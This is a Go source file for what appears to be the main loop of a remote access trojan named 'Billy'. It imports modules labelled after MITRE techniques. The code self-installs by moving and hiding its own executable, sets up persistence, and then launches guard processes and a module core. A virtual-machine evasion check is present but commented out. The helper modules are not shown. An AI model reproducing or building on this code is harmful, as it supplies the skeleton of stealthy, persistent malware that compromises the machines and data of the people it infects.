package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/dependencies"
	"Billy/agent/internal/modcore"
	"context"
	"fmt"
	"log/slog"
	"os"
)

func Run() {
	//if !virtualization.New().Check() {
	//	os.Exit(0)
	//}

	if !persistence.New().CheckExists() {
		selfInstalling()
		os.Exit(0)
	}

	fmt.Println("Launched...")

	//func() {
	//	defer func() {
	//		if r := recover(); r != nil {
	//			fmt.Printf("Panic: %v\n", r)
	//		}
	//	}()
	///
	//	deps, err := dependencies.NewDependencies()
	//	if err != nil {
	//		fmt.Println(err.Error())
	//		return
	//	}
	//	_ = deps
	//}()

	deps, err := dependencies.NewDependencies()
	if err != nil {
		fmt.Println(err.Error())
		return
	}

	fmt.Println("1")

	defer deps.Close()

	guardprocesses.New().BackgroundTasks()

	fmt.Println("2")

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	modCoreService := modcore.New(deps)

	fmt.Println("3")

	slog.Info("Starting ModCore subsystem...")
	if err := modCoreService.Start(ctx); err != nil {
		fmt.Printf("Critical error in ModCore: %v", err)
		slog.Error(fmt.Sprintf("Critical error in ModCore: %v", err))
	}
}

func selfInstalling() error {
	currentPath, _ := os.Executable()

	if err := masquerading.New().MigrateAndHide(currentPath); err != nil {
		return err
	}

	return persistence.New().Setup()
}
